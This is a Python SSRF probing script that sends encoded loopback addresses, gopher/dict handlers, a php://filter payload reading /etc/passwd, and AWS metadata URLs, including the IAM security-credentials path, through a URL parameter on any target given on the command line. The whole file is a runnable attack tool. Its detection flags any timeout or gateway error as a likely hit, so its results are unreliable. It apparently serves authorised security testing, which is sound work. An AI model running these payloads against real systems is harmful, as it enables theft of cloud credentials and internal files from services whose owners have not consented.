#!/usr/bin/env python3
"""
advanced_ssrf_test.py

Advanced SSRF Testing Module
Tests alternative IP representations and exotic handlers

Includes:
- Alternative IP formats (octal, hex, integer)
- Exotic handlers (gopher://, dict://, php://, jar://, tftp://)
- IPv6 addresses
- Wildcard DNS (xip.io, nip.io)
- AWS EC2 metadata endpoints
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin, quote
from datetime import datetime
import socket

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# Alternative IP representations for 127.0.0.1
ALTERNATIVE_IPS = {
    'octal': [
        'http://0177.1/',
        'http://0177.0.0.1/',
        'http://017700000001/',  # All octal
    ],
    'hex': [
        'http://0x7f.1/',
        'http://0x7f.0x0.0x0.0x1/',
        'http://0x7f000001/',  # All hex
    ],
    'integer': [
        'http://2130706433/',  # 127.0.0.1 as integer
        'http://3232235521/',  # 192.168.0.1 as integer
    ],
    'dotted_zero': [
        'http://127.000.000.1/',
        'http://127.0.0.1/',
    ],
    'ipv6': [
        'http://[::1]/',
        'http://[::]/',
        'http://[0:0:0:0:0:0:0:1]/',
    ],
}

# Exotic protocol handlers
EXOTIC_HANDLERS = [
    'gopher://127.0.0.1:80/',
    'dict://127.0.0.1:80/',
    'php://filter/read=string.rot13/resource=file:///etc/passwd',
    'jar:http://127.0.0.1/',
    'tftp://127.0.0.1/',
]

# AWS EC2 metadata endpoints
AWS_METADATA_ENDPOINTS = [
    'http://169.254.169.254/latest/meta-data/',
    'http://169.254.169.254/latest/meta-data/local-hostname',
    'http://169.254.169.254/latest/meta-data/public-hostname',
    'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
    'http://169.254.169.254/latest/user-data',
]

# Wildcard DNS services (for testing)
WILDCARD_DNS = {
    'xip.io': [
        '10.0.0.1.xip.io',
        'www.10.0.0.1.xip.io',
        'mysite.10.0.0.1.xip.io',
    ],
    'nip.io': [
        '10.0.0.1.nip.io',
        'app.10.0.0.1.nip.io',
    ],
}

def test_ssrf_endpoint(endpoint_url, param_name, test_url, session):
    """Test SSRF with a specific URL format."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'test_url': test_url,
        'status_code': None,
        'response_time': None,
        'response_length': None,
        'potential_ssrf': False,
        'error': None
    }
    
    # Build test request
    if '?' in endpoint_url:
        full_url = f"{endpoint_url}&{param_name}={quote(test_url)}"
    else:
        full_url = f"{endpoint_url}?{param_name}={quote(test_url)}"
    
    try:
        import time
        start = time.time()
        resp = session.get(full_url, timeout=15, verify=False, allow_redirects=False)
        elapsed = time.time() - start
        
        result['status_code'] = resp.status_code
        result['response_time'] = round(elapsed, 3)
        result['response_length'] = len(resp.text)
        
        # Indicators of SSRF
        # 1. Different response time (might indicate network request)
        # 2. Error messages mentioning connection/network
        # 3. Response contains content from test URL
        # 4. Status codes indicating connection attempts
        
        if elapsed > 2.0:  # Slow response might indicate network request
            result['potential_ssrf'] = True
        
        error_indicators = ['connection', 'refused', 'timeout', 'network', 'dns', 'resolve']
        if any(indicator in resp.text.lower() for indicator in error_indicators):
            result['potential_ssrf'] = True
        
        if resp.status_code in [502, 503, 504]:  # Gateway errors might indicate SSRF attempt
            result['potential_ssrf'] = True
    
    except requests.exceptions.Timeout:
        result['error'] = 'Timeout'
        result['potential_ssrf'] = True  # Timeout might indicate SSRF attempt
    except Exception as e:
        result['error'] = str(e)
    
    return result

def test_aws_metadata(endpoint_url, param_name, session):
    """Test AWS EC2 metadata endpoint access."""
    results = []
    
    for metadata_url in AWS_METADATA_ENDPOINTS[:3]:  # Limit to 3
        result = test_ssrf_endpoint(endpoint_url, param_name, metadata_url, session)
        result['type'] = 'aws_metadata'
        results.append(result)
    
    return results

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 advanced_ssrf_test.py <BASE_URL> [endpoint] [param]")
        print("Example: python3 advanced_ssrf_test.py http://target.com /api/fetch url")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else '/api/fetch'
    param_name = sys.argv[3] if len(sys.argv) > 3 else 'url'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"advanced_ssrf_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("Advanced SSRF Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print(f"Parameter: {param_name}")
    print("")
    print("[*] ADVANCED MODULE - Testing alternative IP formats")
    print("    Includes: octal, hex, integer, IPv6, exotic handlers")
    print("")
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'AdvancedSSRFTest/1.0',
        'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
    })
    
    full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
    
    all_results = []
    
    # Test alternative IP formats
    print("[*] Testing alternative IP representations...")
    for ip_type, ip_list in ALTERNATIVE_IPS.items():
        print(f"  → {ip_type} format...")
        for ip in ip_list[:2]:  # Limit to 2 per type
            result = test_ssrf_endpoint(full_endpoint, param_name, ip, session)
            result['ip_type'] = ip_type
            all_results.append(result)
    
    # Test exotic handlers
    print("\n[*] Testing exotic protocol handlers...")
    for handler in EXOTIC_HANDLERS[:3]:  # Limit to 3
        result = test_ssrf_endpoint(full_endpoint, param_name, handler, session)
        result['handler_type'] = 'exotic'
        all_results.append(result)
    
    # Test AWS metadata
    print("\n[*] Testing AWS EC2 metadata endpoints...")
    aws_results = test_aws_metadata(full_endpoint, param_name, session)
    all_results.extend(aws_results)
    
    # Save results
    summary_path = os.path.join(results_dir, 'advanced_ssrf_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'param': param_name,
            'timestamp': timestamp,
            'total_tests': len(all_results),
            'potential_ssrf': len([r for r in all_results if r.get('potential_ssrf')]),
            'test_results': all_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  Total tests: {len(all_results)}")
    print(f"  Potential SSRF: {len([r for r in all_results if r.get('potential_ssrf')])}")
    
    if aws_results:
        aws_positive = [r for r in aws_results if r.get('potential_ssrf')]
        if aws_positive:
            print(f"  [CRITICAL] AWS metadata access possible: {len(aws_positive)} endpoint(s)")

if __name__ == "__main__":
    main()



